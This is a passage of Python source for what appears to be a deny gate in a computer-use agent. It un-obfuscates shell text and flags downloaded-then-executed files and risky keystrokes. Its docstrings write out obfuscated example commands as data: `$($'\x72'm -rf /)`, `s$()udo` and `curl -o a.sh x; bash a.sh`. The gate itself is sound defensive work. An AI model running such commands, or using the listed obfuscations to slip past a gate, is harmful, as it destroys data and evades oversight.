            value, i = _ansi_c_escape(body, i)
            piece = value if isinstance(value, str) else _ansi_c_char(value)
        else:
            piece, i = body[i], i + 1
        if piece == "\0":
            if cut:
                break
            piece = "_"
        out.append(piece)
    return "".join(out)


# Where a word starts, so a # there begins a comment: after a blank, a
# newline or one of ; & | ( ) < >, as in bash (other whitespace is part of
# the word).
_WORD_START = frozenset(" \t\n;&|()<>")


def _heredoc_word(text: str, i: int, limit: int) -> tuple[str, bool, bool, int]:
    """The here-document after `<<` at text[i]: its delimiter, whether any
    part of it is quoted (then bash expands nothing in the body), whether
    `<<-` strips leading tabs, and where the word ends."""
    strip = i < limit and text[i] == "-"
    i += strip
    while i < limit and text[i] in " \t":
        i += 1
    j = i
    while j < limit and not text[j].isspace() and text[j] not in ";&|()<>":
        j += 1
    word = text[i:j]
    quoted = any(ch in word for ch in "'\"\\")
    return word.replace("'", "").replace('"', "").replace("\\", ""), quoted, strip, j


def _line_index(text: str) -> tuple[dict[str, list[tuple[int, int]]], dict[str, list[tuple[int, int]]]]:
    """Every line's (start, end) by its text, and by its text without
    leading tabs (for `<<-`): one pass, so finding a delimiter line is a
    lookup, not a scan (nested here-documents were quadratic)."""
    exact: dict[str, list[tuple[int, int]]] = {}
    tabs: dict[str, list[tuple[int, int]]] = {}
    i, n = 0, len(text)
    while i <= n:
        j = text.find("\n", i)
        end = n if j < 0 else j
        line = text[i:end]
        exact.setdefault(line, []).append((i, end))
        tabs.setdefault(line.lstrip("\t"), []).append((i, end))
        if j < 0:
            break
        i = j + 1
    return exact, tabs


def _heredoc_end(lines, i: int, limit: int, delim: str, strip: bool) -> tuple[int, int]:
    """Where a here-document body that starts at text[i] (a line start)
    ends: the start and end of its delimiter line, both `limit` when there
    is none before it."""
    found = lines[strip].get(delim, [])
    k = bisect.bisect_left(found, (i, -1))
    if k < len(found) and found[k][1] <= limit:
        return found[k]
    return limit, limit


def _closing_backtick(text: str, i: int, limit: int) -> int:
    """The closing ` of the substitution opened at text[i]: bash finds it
    first (only a backslash escapes one), then parses what is between."""
    j = i + 1
    while j < limit and text[j] != "`":
        j += 2 if text[j] == "\\" else 1
    return min(j, limit)


# Characters after which a command starts (cmd_pos in _bash_reading): bash's
# control operators, a subshell's or a case pattern's ( and ), a newline.
_CMD_SEP = frozenset(";&|()\n")
# Reserved words a command may follow (`then case ...`, `! case ...`,
# `coproc case ...`, `time -p case ...`).
_LEAD_WORDS = frozenset(("if", "then", "else", "elif", "while", "until", "do", "time", "-p", "!", "{", "coproc"))
# Words after which esac is reserved but case is not: the end of a compound
# command (`fi esac`, `done esac`, `} esac`, `]] esac`) and the `in` of a case.
_END_WORDS = frozenset(("fi", "done", "}", "]]"))


def _bare_word(text: str, i: int, limit: int) -> str:
    """The word at text[i] if it is at most 8 characters long and ends at a
    blank, a metacharacter or limit; "" otherwise. Reads at most 9
    characters, so the reader stays linear."""
    j, end = i, min(limit, i + 9)
    while j < end and text[j] not in _WORD_START:
        j += 1
    return text[i:j] if j < end or j == limit else ""


def _paren_pairs(text: str) -> dict[int, int]:
    """Each ( with the ) that closes it, as bash pairs them when it looks
    for the )) of $((: '...' and $'...' are skipped, a backslash escapes
    the next character, and inside "..." only a $( opens one (its command
    reads quotes afresh up to its )). Linear."""
    pairs: dict[int, int] = {}
    opened: list[tuple[int, bool]] = []  # (index, whether it left a "...")
    in_dq = [False]
    n = len(text)
    k = 0
    while k < n:
        ch = text[k]
        if ch == "\\":
            k += 2
            continue
        if in_dq[-1]:
            if ch == '"':
                in_dq.pop()
            elif ch == "$" and text.startswith("(", k + 1):
                opened.append((k + 1, True))
                in_dq.append(False)
                k += 2
                continue
        elif ch == "'":
            escapes = k > 0 and text[k - 1] == "$"
            k += 1
            while k < n and text[k] != "'":
                k += 2 if escapes and text[k] == "\\" else 1
        elif ch == '"':
            in_dq.append(True)
        elif ch == "(":
            opened.append((k, False))
        elif ch == ")" and opened:
            o, left_dq = opened.pop()
            pairs[o] = k
            if left_dq:
                in_dq.pop()
        k += 1
    return pairs


def _arithmetic(pairs: dict[int, int], i: int, limit: int) -> bool:
    """Whether the (( at text[i] is arithmetic: bash reads it so only when
    its two ( close together as )) (before limit). Otherwise it is two
    subshells, and $((echo x); y) a command substitution."""
    inner = pairs.get(i + 1)
    return inner is not None and pairs.get(i) == inner + 1 and inner + 1 < limit


def _bash_reading(text: str, cut: bool, legacy: bool = False) -> str:
    r"""ansi_c_strings with quotes: $'...' decoded only where bash decodes
    it. A stack of contexts keeps it linear (no recursion): a command (the
    text, $(...) or `...`), arithmetic ($((...)), ((...))), "...", ${...}
    and a here-document body. Inside "...", ${...} and an unquoted
    here-document, bash parses $(...), `...` and ${...} again, so
    "$($'\x72'm -rf /)" runs rm; $'...' itself is decoded in a command, in
    arithmetic and in ${...} (bash's extquote), not in "..." or a
    here-document. '...' and a quoted here-document are read as written.

    With legacy, case and esac count wherever a word starts and $(( and ((
    are always arithmetic, as #340 read them; normalize_for_deny checks both
    readings, so the newer one can only add denies."""
    out: list[str] = []
    n = len(text)
    # [kind, closer, depth, limit, after, cases, cmd_pos]: kind "cmd"
    # (closer "", ")" or "`"), "ar", "dq", "par" or "hd"; depth counts ( to
    # the closer; limit is where it ends (the closing ` or the end of a
    # here-document body), after is where the text goes on (past that ` or
    # the delimiter line); cases counts open `case` words, whose patterns
    # end in a ) that closes nothing; cmd_pos is whether a command word
    # may start here (only there is case a reserved word: `echo case x` is
    # an argument), esac_pos whether esac is reserved here (also after `fi`,
    # `;;` or the `in` of a case), fname whether the next word names a
    # function (`function f case ...`).
    stack: list[list] = [["cmd", "", 0, n, n, 0, True, True, False]]
    pairs: dict[int, int] | None = None
    pending: list[tuple[str, bool, bool]] = []
    lines = None
    i = 0
    while True:
        while len(stack) > 1 and i >= stack[-1][3]:
            ctx = stack.pop()
            if i < ctx[4]:
                out.append(text[i : ctx[4]])
                i = ctx[4]
        if i >= n:
            break
        ctx = stack[-1]
        kind, closer, limit = ctx[0], ctx[1], ctx[3]
        c = text[i]
        if kind == "cmd":
            at_cmd, at_esac = ctx[6], ctx[7]
            if c not in " \t":
                sep = c in _CMD_SEP
                # ;; ;& ;;& end a case item: a pattern follows, where esac is
                # reserved and case is a word.
                ctx[6] = sep and not (ctx[5] and c in ";&" and i > 0 and text[i - 1] == ";")
                ctx[7] = sep
        if c == "\\":
            out.append(text[i : min(i + 2, limit)])
            i = min(i + 2, limit)
            continue
        if c == "`":
            close = _closing_backtick(text, i, limit)
            stack.append(["cmd", "`", 0, close, min(close + 1, limit), 0, True, True, False])
            out.append(c)
            i += 1
            continue
        if c == "$" and i + 1 < limit:
            nxt = text[i + 1]
            if nxt == "$":
                out.append("$$")
                i += 2
                continue
            if nxt == "(" and text.startswith("$((", i):
                pairs = _paren_pairs(text) if pairs is None and not legacy else pairs
                if legacy or _arithmetic(pairs, i + 1, limit):
                    stack.append(["ar", "", 0, limit, limit, 0, False, False, False])
                    out.append("$((")
                    i += 3
                    continue
            if nxt == "(":
                stack.append(["cmd", ")", 0, limit, limit, 0, True, True, False])
                out.append("$(")
                i += 2
                continue
            if nxt == "{":
                stack.append(["par", "", 0, limit, limit, 0, False, False, False])
                out.append("${")
                i += 2
                continue
            if nxt == "'" and kind in ("cmd", "ar", "par"):
                j = i + 2
                while j < limit and text[j] != "'":
                    j += 2 if text[j] == "\\" else 1
                if j >= limit:
                    out.append(text[i:limit])
                    i = limit
                    continue
                out.append(_ansi_c_body(text[i + 2 : j], cut))
                i = j + 1
                continue
            if nxt == '"' and kind in ("cmd", "par"):
                i += 1  # the $ of $"..." goes: the string reads like "..."
                continue
        if kind == "dq":
            if c == '"':
                stack.pop()
        elif kind == "par":
            if c == "}":
                stack.pop()  # bash ends ${...} at the first }: a bare { does not nest
            elif c == '"':
                stack.append(["dq", "", 0, limit, limit, 0, False, False, False])
            elif c == "'":
                # Paired even inside "${...}" (bash 5.2: "${x:-'}'}" is '}').
                j = text.find("'", i + 1, limit)
                j = limit if j < 0 else j + 1
                out.append(text[i:j])
                i = j
                continue
        elif kind == "ar":
            if c == "(":
                ctx[2] += 1
            elif c == ")" and ctx[2]:
                ctx[2] -= 1
            elif c == ")":
                stack.pop()
                end = i + 2 if text.startswith("))", i) else i + 1
                out.append(text[i:end])
                i = end
                continue
        elif kind == "cmd":
            if c == "'":
                j = text.find("'", i + 1, limit)
                j = limit if j < 0 else j + 1
                out.append(text[i:j])
                i = j
                continue
            word = i == 0 or text[i - 1] in _WORD_START
            if word and not legacy and c not in _WORD_START:
                if ctx[8]:  # the name in `function NAME`: a command follows
                    j = i
                    while j < limit and text[j] not in _WORD_START:
                        j += 1
                    out.append(text[i:j])
                    i = j
                    ctx[6], ctx[7], ctx[8] = True, True, False
                    continue
                w = _bare_word(text, i, limit)
                reserved = None
                if at_cmd and w in _LEAD_WORDS:
                    reserved = (True, True, False)
                elif at_cmd and w == "function":
                    reserved = (False, False, True)
                elif (at_cmd and w in _END_WORDS) or w == "]]" or (w == "in" and ctx[5] and not at_cmd):
                    reserved = (False, True, False)
                elif at_esac and w == "esac":
                    ctx[5] = max(ctx[5] - 1, 0)
                    reserved = (False, True, False)
                if reserved:
                    out.append(w)
                    i += len(w)
                    ctx[6], ctx[7], ctx[8] = reserved
                    continue
            dparen = word and text.startswith("((", i)
            if dparen and not legacy:
                pairs = _paren_pairs(text) if pairs is None else pairs
            if c == '"':
                stack.append(["dq", "", 0, limit, limit, 0, False, False, False])
            elif dparen and (legacy or _arithmetic(pairs, i, limit)):
                stack.append(["ar", "", 0, limit, limit, 0, False, False, False])
                out.append("((")
                i += 2
                continue
            elif c == "(" and closer == ")":
                ctx[2] += 1
            elif c == ")" and closer == ")" and ctx[2]:
                ctx[2] -= 1
            elif c == ")" and closer == ")" and not ctx[5]:
                stack.pop()
            elif (word if legacy else at_cmd) and text.startswith("case", i) and text[i + 4 : i + 5].isspace():
                ctx[5] += 1
            elif (
                legacy
                and word
                and text.startswith("esac", i)
                and text[i + 4 : i + 5] in ("", " ", "\t", "\n", ";", "&", "|", ")")
            ):
                ctx[5] = max(ctx[5] - 1, 0)
            elif c == "#" and word:
                j = i
                while j < limit and text[j] not in LINE_BREAKS:
                    j += 1
                out.append(text[i:j])
                i = j
                continue
            elif c == "<" and text.startswith("<<", i) and not text.startswith("<<<", i):
                delim, quoted, strip, j = _heredoc_word(text, i + 2, limit)
                if delim:
                    pending.append((delim, quoted, strip))
                out.append(text[i:j])
                i = j
                continue
            elif c == "\n" and pending:
                out.append(c)
                i += 1
                delim, quoted, strip = pending.pop(0)
                if lines is None:
                    lines = _line_index(text)
                body_end, line_end = _heredoc_end(lines, i, limit, delim, strip)
                if quoted:
                    out.append(text[i:line_end])
                    i = line_end
                else:
                    stack.append(["hd", "", 0, body_end, line_end, 0, False, False, False])
                continue
        out.append(c)
        i += 1
    return "".join(out)


def ansi_c_strings(text: str, quotes: bool = True, cut: bool = True, legacy: bool = False) -> str:
    r"""Every $'...' replaced with what bash puts in the word (_ansi_c_body),
    and $"..." read like "..." ($"sh" runs sh). Characters typed as they are
    stay as they are; a $' with no closing quote leaves the rest as written.
    A body ends at the first ' that no backslash escapes.

    With quotes, only where bash decodes one (_bash_reading): not inside
    '...', "...", a comment or a here-document, or after \$ or $$, but again
    inside $(...), `...` and ${...} wherever they stand (grep 'a$' f \0;
    sudo ls runs sudo ls, echo "$($'\x72'm -rf /)" runs rm). Without quotes,
    every $' starts one. With cut, a NUL drops the rest of its string.
    With legacy, case, esac and $(( are read as #340 read them
    (_bash_reading). Linear: every character is read once."""
    if quotes:
        return _bash_reading(text, cut, legacy)
    out: list[str] = []
    i, n = 0, len(text)
    while i < n:
        c = text[i]
        nxt = text[i + 1] if c == "$" and i + 1 < n else ""
        if nxt == '"':
            i += 1  # the $ of $"..." goes: the string reads like "..."
            continue
        if nxt != "'":
            out.append(c)
            i += 1
            continue
        j = i + 2
        while j < n and text[j] != "'":
            j += 2 if text[j] == "\\" else 1
        if j >= n:
            out.append(text[i:])
            break
        out.append(_ansi_c_body(text[i + 2 : j], cut))
        i = j + 1
    return "".join(out)


# main's reading of $'...' before #340 (#321), kept as it was: \xHH and
# octal escapes in a body of word characters, ".", "/" and "-", cut at a
# NUL. normalize_for_deny checks it with the others, so the gate is never
# laxer than that reading.
_ANSI_C_V1 = re.compile(r"\$'((?:[\w./-]|\\x[0-9a-fA-F]{1,2}+|\\[0-7]{1,3}+)*+)'")
_ANSI_C_V1_ESCAPE = re.compile(r"\\x([0-9a-fA-F]{1,2})|\\([0-7]{1,3})")


def _ansi_c_v1_char(m: re.Match) -> str:
    ch = chr(int(m.group(1), 16) if m.group(1) else int(m.group(2), 8))
    return ch if ch == "\0" or _ANSI_C_KEEP.fullmatch(ch) else "_"


def ansi_c_strings_v1(text: str) -> str:
    """main's $'...' reading before #340 (see _ANSI_C_V1)."""
    return _ANSI_C_V1.sub(lambda m: _ANSI_C_V1_ESCAPE.sub(_ansi_c_v1_char, m.group(1)).split("\0", 1)[0], text)


def ansi_c_spells_command(text: str) -> bool:
    r"""Whether a $'...' anywhere in the text (also inside quotes) has a
    \x, \u, \U or octal escape that decodes to an ASCII letter or digit, the
    stuff of a command name, as in $'\x73'udo. Such text asks (text_rules).
    Escapes for quotes, punctuation, whitespace and colours do not:
    $'It\x27s', cut -d $'\x3a', $'\n', $'\x1b[31m'. Linear: the quote of
    the next $' always ends the body before it, so each character is read
    once."""
    n = len(text)
    i = text.find("$'")
    while i >= 0:
        j = i + 2
        while j < n and text[j] != "'":
            if text[j] != "\\":
                j += 1
                continue
            if j + 1 < n and text[j + 1] in "xuU01234567":
                value, j = _ansi_c_escape(text, j)
                if isinstance(value, int) and value < 0x80 and chr(value).isalnum():
                    return True
            else:
                j += 2
        i = text.find("$'", max(j - 1, i + 2))
    return False


# text_rules asks before text with such an escape (ansi_c_spells_command).
ESCAPED_REASON = "types text spelled in escape codes"


# normalize_for_deny joins its readings with this: a line break ends each
# command and the ";" keeps \s in a rule from spanning two readings.
READINGS_SEP = "\n;\n"


def join_continuations(text: str) -> str:
    """The text as the shell reads it after a backslash before a line break:
    both gone, the lines joined with nothing between them (`su\\` Return `do`
    is `sudo`). Any character that types as Return counts, and so does CR LF."""
    return _CONTINUATION.sub("", re.sub(r"\\\r\n", "", text))


# What the shell reads as blank inside an empty substitution: $( ), ` `.
_SUBST_BLANK = frozenset(" \t\n\r\f\v")


def _drop_empty_substitutions(text: str) -> str:
    """The text without command substitutions that hold only blanks, which
    expand to nothing (public #3205): s$()udo and s``udo run sudo, `| s$( )h`
    runs sh, and so do nested ones ($($()), $(``)). A $( closes at its own
    ), past inner ( ) pairs; a backtick closes at the next backtick. One pass,
    linear: a group that turns out empty is cut from the output when it
    closes, and so is a group around it that only held such groups."""
    out: list[str] = []
    # Open groups: the kind ("$" for $(, "(" for a plain bracket, "`"), where
    # the group starts in `out`, and the last non-blank index before it.
    opens: list[tuple[str, int, int]] = []
    ticks = 0  # backtick groups open on the stack
    last = -1  # index in `out` of the last character that is not blank
    i, n = 0, len(text)
    while i < n:
        c = text[i]
        if c == "$" and i + 1 < n and text[i + 1] == "(":
            opens.append(("$", len(out), last))
            out += "$("
            last = len(out) - 1
            i += 2
            continue
        if c == "`" and ticks:
            while opens[-1][0] != "`":
                opens.pop()
            _, at, before = opens.pop()
            ticks -= 1
            if last == at:  # only the opening backtick since it opened
                del out[at:]
                last = before
            else:
                out.append(c)
                last = len(out) - 1
            i += 1
            continue
        if c == "`":
            opens.append(("`", len(out), last))
            ticks += 1
            out.append(c)
            last = len(out) - 1
            i += 1
            continue
        if c == "(" and opens:
            opens.append(("(", len(out), last))
        elif c == ")" and opens and opens[-1][0] in "$(":
            kind, at, before = opens.pop()
            if kind == "$" and last == at + 1:  # only "$(" since it opened
                del out[at:]
                last = before
                i += 1
                continue
        out.append(c)
        if c not in _SUBST_BLANK:
            last = len(out) - 1
        i += 1
    return "".join(out)


def _flatten_substitutions(text: str) -> str:
    """Brackets and backticks inside a command substitution read as blanks,
    so the substitution rules in DENY_TEXT, which end a substitution at its
    first ) or backtick, read to its real end (public #3205): `bash -c
    "$(echo $(true); curl x)"` reads as `bash -c "$(echo   true ; curl x)"`.
    A $(, <( or =( ends at the ) that closes it, counting the ( ) pairs in
    it; one never closed runs to the end of the text. A backtick group ends
    at the next backtick. Linear: each character is read once."""
    out = list(text)
    i, n = 0, len(text)
    while i < n:
        c = text[i]
        if c == "`":
            j = text.find("`", i + 1)
            j = n if j < 0 else j
            for k in range(i + 1, j):
                if out[k] in "()":
                    out[k] = " "
            i = j + 1
            continue
        if c in "$<=" and i + 1 < n and text[i + 1] == "(":
            depth, k = 1, i + 2
            while k < n:
                ch = text[k]
                if ch == "(":
                    depth += 1
                    out[k] = " "
                elif ch == ")":
                    depth -= 1
                    if depth == 0:
                        break
                    out[k] = " "
                elif ch == "`":
                    out[k] = " "
                k += 1
            i = k + 1
            continue
        i += 1
    return "".join(out)


# What the shell reads as empty or as written, for the reading below. ASCII
# classes only, so the Rust gate (deny.rs) reads the same characters.
# $@ and $* hold no arguments at an interactive prompt.
_EMPTY_PARAMS = re.compile(r"\$(?:[@*]|\{[@*]\})")
_LIT_WORDS = r"[^ \t\n\r\f\v;&|()<>'\"`$\\]+(?:[ \t]+[^ \t\n\r\f\v;&|()<>'\"`$\\]+)*"
_LIT_VALUE = rf"(?:'([^'\n]*)'|\"([^\"$`\\\n]*)\"|({_LIT_WORDS}))"
# $(printf rm), $(echo su), `printf sh`: the output is the words as written.
_LITERAL_OUTPUT = re.compile(
    rf"\$\((?:printf|echo)(?:[ \t]+-[A-Za-z]+)*[ \t]+{_LIT_VALUE}[ \t]*\)"
    rf"|`(?:printf|echo)(?:[ \t]+-[A-Za-z]+)*[ \t]+{_LIT_VALUE}[ \t]*`"
)
# name=value at the start of a command: a quoted or plain word, or a command
# substitution with no brackets inside (x=$(curl x), x="`wget -qO- x`").
_ASSIGN = re.compile(
    r"(?:^|[ \t\n\r\f\v;&|(])([A-Za-z_][A-Za-z0-9_]*)="
    r"(?:'([^'\n]*)'|\"?(\$\([^()\n]*\)|`[^`\n]*`)\"?|\"([^\"$`\\\n]*)\"|([^ \t\n\r\f\v;&|()<>'\"`$\\]*))"
)
_VAR_USE = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)")
_MAX_ASSIGNED = 64


def _literal_output(m: re.Match) -> str:
    return next(g for g in m.groups() if g is not None)


def _expand_variables(text: str) -> str:
    """Each $name and ${name} set earlier in the text as name=value read as
    its value (r=rm; $r -rf / is rm -rf /; x=$(curl y); $x runs the fetch).
    The last value set wins; a name set nowhere stays as written."""
    values: dict[str, str] = {}
    for m in _ASSIGN.finditer(text):
        value = next((g for g in m.groups()[1:] if g is not None), "")
        if m.group(3) is not None and value.startswith("`"):
            # x=`curl y`; $x runs the output as $(curl y) does.
            value = f"$({value[1:-1]})"
        values[m.group(1)] = value
        if len(values) >= _MAX_ASSIGNED:
            break
    if not values:
        return text
    return _VAR_USE.sub(lambda m: values.get(m.group(1) or m.group(2), m.group(0)), text)


def substitution_reading(text: str) -> str:
    """normalize_for_deny's added reading of what the shell substitutes:
    $@ and $* dropped, $(printf x) and $(echo x) read as x, variables set
    on the line read as their values, then empty substitutions dropped
    (_drop_empty_substitutions, public #3205) and brackets inside the rest
    blanked (_flatten_substitutions)."""
    if "(" not in text and "`" not in text and "$" not in text:
        return text
    text = _EMPTY_PARAMS.sub("", text)
    text = _LITERAL_OUTPUT.sub(_literal_output, text)
    text = _expand_variables(text)
    return _flatten_substitutions(_drop_empty_substitutions(text))


def normalize_for_deny(text: str) -> str:
    """Undo shell obfuscation for the deny check only; the typed text is unchanged."""
    out = re.sub(r"\$\{IFS\}|\$IFS", " ", text)
    # A backslash before a line break continues the command on the next line.
    # The shell joins the two with nothing between them; this keeps a space,
    # and text_rules also checks the text joined the shell's way
    # (join_continuations), so "su\" Return "do ls" reads as "sudo ls" while
    # "sudo \" Return "ls" still reads as sudo.
    out = re.sub(r"\\\r?\n", " ", out)
    # Quotes inside or around a bare word vanish in the shell: ba''sh,
    # b"a"sh, 'sh' and $'curl' run bash, sh and curl. $'...' is read as bash
    # reads it (ansi_c_strings): $'\x73h', $'\163h', $'sh' and $'\563h'
    # run sh, and a NUL drops the rest of that string. Each way of reading
    # it (following bash's quoting or not, with the NUL cut or not) is
    # checked: the result joins the distinct readings (READINGS_SEP), so
    # reading it another way can only add a deny.
    # main's reading before #340 (ansi_c_strings_v1) comes first and as it
    # was, so this is never laxer than main.
    # All seven readings are identical without dollar-quoted strings. Avoid
    # parsing the same text repeatedly, but still undo plain quotes and escapes.
    readings: Iterable[str] = (out,)
    if "$'" in out or '$"' in out:
        # Only a literal NUL or a backslash escape can produce a NUL in
        # _ansi_c_body. Otherwise cutting and keeping give identical text
        # in every quoting mode, even inside nested substitutions.
        cuts = (True, False) if "\\" in out or "\0" in out else (True,)
        readings = dict.fromkeys(
            [ansi_c_strings_v1(out)]
            + [
                ansi_c_strings(out, q, c, legacy)
                for q, legacy in ((True, False), (True, True), (False, False))
                for c in cuts
            ]
        )
    readings = list(readings)
    done = list(dict.fromkeys(_unquoted(r) for r in readings))
    # Each reading also comes read with empty substitutions dropped and
    # brackets inside substitutions blanked (substitution_reading, public
    # #3205): more readings, so they can only add a deny. They come first,
    # and only those that differ from every reading above: the text main
    # gave is the end of this one, so every match it had is still found. A
    # substitution rule scans from each $( to the end of the joined text;
    # these hold few open groups, so `sh$(` repeated to the type cap is
    # about as slow as without them.
    extra = dict.fromkeys(_unquoted(substitution_reading(r)) for r in readings)
    return READINGS_SEP.join([r for r in extra if r not in done] + done)


def _unquoted(r: str) -> str:
    """One reading with quotes around plain words and backslash escapes
    undone, as the shell does (normalize_for_deny)."""
    r = re.sub(r"""(['"])([\w./-]*)\1""", r"\2", r)
    # The shell drops a backslash before a letter, digit, - . or /: s\udo
    # runs sudo and rm \-rf / runs rm -rf /. Not before _: sudo\_ is the
    # word sudo_, and keeping the backslash still reads it as sudo.
    return re.sub(r"\\(?=[A-Za-z0-9./-])", "", r)


def normalize_for_deny_v1(text: str) -> str:
    """normalize_for_deny as main had it before #340, with only main's
    $'...' reading: a test checks the gate never denies less than this."""
    out = re.sub(r"\\\r?\n", " ", re.sub(r"\$\{IFS\}|\$IFS", " ", text))
    out = re.sub(r"""(['"])([\w./-]*)\1""", r"\2", ansi_c_strings_v1(out))
    return re.sub(r"\\(?=[A-Za-z0-9])", "", out)


# Download, then run the file in a later command: `curl -o a.sh x; bash a.sh`,
# `wget -O a.sh x && sh a.sh`, `curl -O x/a.sh && chmod +x a.sh && ./a.sh`.
# Only the places a download is saved to count as saved names, in a command
# with curl or wget in it: the -o/-O target (also `-oa.sh`, `-fsSLo a.sh`,
# `--output-document=a.sh`), a `> a.sh` or `| tee a.sh` target, and the last
# part of a URL path in the curl or wget stage, which curl -O and wget save
# to. A later command runs one when a pipeline stage starts (after wrappers
# such as env, nohup or timeout 5) with a shell, python, perl, ruby, node,
# php, osascript, source or `.` whose first argument is that file, or with
# the file as a path (`./a.sh`, `/tmp/a.sh`). Reading the file (`cat
# file.json`), running a local script on it (`python3 parse.py file.json`)
# or prose that names curl (`curl is great; python is better`) is not
# denied. The check stops at a line break, as the pipe scan in DENY_TEXT
# does. Names compare by their last path part, ASCII letters folded.
# Plain Python, not one more regex: matching a saved name against a later
# command needs a backreference, which can go quadratic at the
# 2,000-character `type` cap. One pass, so the cost is linear. ASCII
# classes only, so the Rust gate (clients/brain/gate/src/deny.rs,
# runs_downloaded_file) reads words the same way.
_LINE_SPLIT = re.compile(r"[\r\n]+")
_COMMAND_LIST_SPLIT = re.compile(r"[;&]+")
_WORD = re.compile(r"""[^ \t\n\r\f\v'"<>|]+""")
_SAVE_TOKEN = re.compile(r"""[^ \t\n\r\f\v'"<>|]+|>""")
_FETCH_NAMES = frozenset({"curl", "wget"})
_OUTPUT_OPTION = re.compile(r"-[A-Za-z0-9]*[oO]|--output|--output-document")
_ATTACHED_OUTPUT = re.compile(r"--(?:output|output-document)=(.+)|-[A-Za-z0-9]*?[oO](.+)")
_RUNNER_NAME = re.compile(
    r"(?:(?:ba|z|da|k|a|c|tc|mk|ya)?sh|fish|python[0-9.]*|perl[0-9.]*|ruby|node(?:js)?|php[0-9.]*|osascript|source|\.)",
    re.I | re.A,
)
_WRAP_NAME = re.compile(_WRAP, re.I | re.A)
_WRAP_ARG = re.compile(r"[A-Za-z0-9_]+=.*|[0-9][0-9.]*[smhdSMHD]?")
_ASCII_LOWER = str.maketrans("ABCDEFGHIJKLMNOPQRSTUVWXYZ", "abcdefghijklmnopqrstuvwxyz")


def _last_part(word: str) -> str:
    return word.rsplit("/", 1)[-1]


def _file_name(word: str) -> str:
    return _last_part(word.rstrip("/")).translate(_ASCII_LOWER)


def _is_fetch(word: str) -> bool:
    return _last_part(word).translate(_ASCII_LOWER) in _FETCH_NAMES


def _add_name(names: set[str], word: str) -> None:
    name = _file_name(word)
    if name and name != "-":
        names.add(name)


def _saved_names(command: str) -> set[str]:
    """Where the curl or wget in this command saves: -o/-O and > targets,
    tee arguments, and URL path ends in the curl or wget stage."""
    names: set[str] = set()
    for stage in command.split("|"):
        tokens = _SAVE_TOKEN.findall(stage)
        fetch = any(_is_fetch(t) for t in tokens)
        tee = bool(tokens) and _file_name(tokens[0]) == "tee"
        take = False
        for i, t in enumerate(tokens):
            if t == ">":
                take = True
                continue
            if take:
                # The target; a URL after -O also counts by its path below.
                take = False
                _add_name(names, t)
            elif t.startswith("-"):
                if _OUTPUT_OPTION.fullmatch(t):
                    take = True
                elif m := _ATTACHED_OUTPUT.fullmatch(t):
                    _add_name(names, m.group(1) or m.group(2))
                continue
            if tee and i > 0:
                _add_name(names, t)
            elif fetch and "/" in t and not _is_fetch(t):
                _add_name(names, re.split(r"[?#]", t, maxsplit=1)[0])
    return names


def _runs_saved(words: list[str], saved: set[str]) -> bool:
    i = 0
    while i < len(words) and (_WRAP_NAME.fullmatch(_last_part(words[i])) or _WRAP_ARG.fullmatch(words[i])):
        i += 1
        while i < len(words) and words[i].startswith("-"):
            i += 1
    if i == len(words):
        return False
    if "/" in words[i] and _file_name(words[i]) in saved:
        return True
    if _RUNNER_NAME.fullmatch(_last_part(words[i])):
        args = [w for w in words[i + 1 :] if not w.startswith("-")]
        return bool(args) and _file_name(args[0]) in saved
    return False


def runs_downloaded_file(text: str) -> bool:
    """True when a later command on the same line runs a file an earlier
    curl or wget on it saved."""
    for line in _LINE_SPLIT.split(text):
        saved: set[str] = set()
        for command in _COMMAND_LIST_SPLIT.split(line):
            if saved and any(_runs_saved(_WORD.findall(stage), saved) for stage in command.split("|")):
                return True
            if any(_is_fetch(w) for w in _WORD.findall(command)):
                saved |= _saved_names(command)
    return False


# Move to Trash, Empty Trash, delete immediately: deleting files.
CONFIRM_COMBOS = [
    {"cmd", "delete"},
    {"cmd", "shift", "delete"},
    {"cmd", "option", "delete"},
]
# Send shortcuts: Cmd+Return sends in Mail replies, Messages, Slack, Gmail and
# Outlook; Cmd+Shift+D is Mail's Send. Windows and Linux: Ctrl+Enter (Outlook,
# Gmail, Teams) and Alt+S (Outlook).
SEND_COMBOS = [{"cmd", "return"}, {"cmd", "shift", "d"}]
WINDOWS_SEND_COMBOS = [{"control", "return"}, {"option", "s"}]
# Keys that act on whatever has keyboard focus: Space and Return press a
# focused button. They are risk-checked, and the name floor reads the focused
# element (the table element of the last `focus #N` / `type #N`, and the
# client's `ax_focus` report).
FOCUS_KEYS = {"return", "space"}
# Control+M and Control+J type a carriage return and a line feed, and
# Control+O runs the line in a shell (bash and zsh): each submits a terminal
# line or a field like Return does. Matched with sides folded
# (rightcontrol is control) and with keys already held.
RETURN_CHORDS = [{"control", "m"}, {"control", "j"}, {"control", "o"}]


def return_chord(keys: Iterable[str]) -> bool:
    """`keys` down together put Return down: Return itself, with any
    modifiers, or a RETURN_CHORDS chord."""
    down = {_unside(k) for k in keys}
    return "return" in down or any(c <= down for c in RETURN_CHORDS)


SAFE_KEYS = {"up", "down", "left", "right", "tab", "escape", "pageup", "pagedown", "home", "end"}
# Delete (Backspace) and Forward Delete erase text in a text input, and delete
# what is selected everywhere else: a mail in Mail, an event in Calendar, a
# note in the Notes list. Only the score guarded them, and a decider scored
# `press delete` on a selected mail 0.1. Outside a text input, or when the
# focused element is unknown, they ask whatever the score (deletes_selection).
DELETE_KEYS = frozenset({"delete", "forwarddelete"})
DELETE_REASON = "where Delete may delete what is selected"


# Text inputs as the clients report them (macOS AX roles; "field", "combobox"
# and "document" from Windows UIA and Linux AT-SPI). Return in one can send a
# message, submit a form or post: a chat composer is a text area like any
# other.
TEXT_INPUT_ROLES = {"AXTextField", "AXTextArea", "AXSearchField", "AXComboBox", "field", "combobox", "document"}
# A terminal as its own role (Linux AT-SPI "terminal"): Return there runs the
# line. Kept apart from TEXT_INPUT_ROLES, where Delete only erases text: in
# a terminal the Delete floor still asks as before.
TERMINAL_ROLES = {"terminal"}
# Single-line inputs, where a search or address field's Return only searches
# or opens the address. A text area or document is never one of these.
SINGLE_LINE_ROLES = {"AXTextField", "AXSearchField", "AXComboBox", "field", "combobox"}
# Browser address bars, by their exact identifier or exact accessible name,
# never by a word in a label ("Email address" and "Search notes" are form
# fields): Safari's and Firefox's identifiers, the Chromium browsers' name,
# and Firefox's placeholder. Compared lowercase.
ADDRESS_BAR_IDS = frozenset({"web_browser_address_and_search_field", "urlbar-input"})
ADDRESS_BAR_NAMES = frozenset({"address and search bar", "search or enter address"})
# Safari's name for its address bar, as the Mac client's focus report gives it
# (the report has the name, not the identifier). Only typed one-line text and
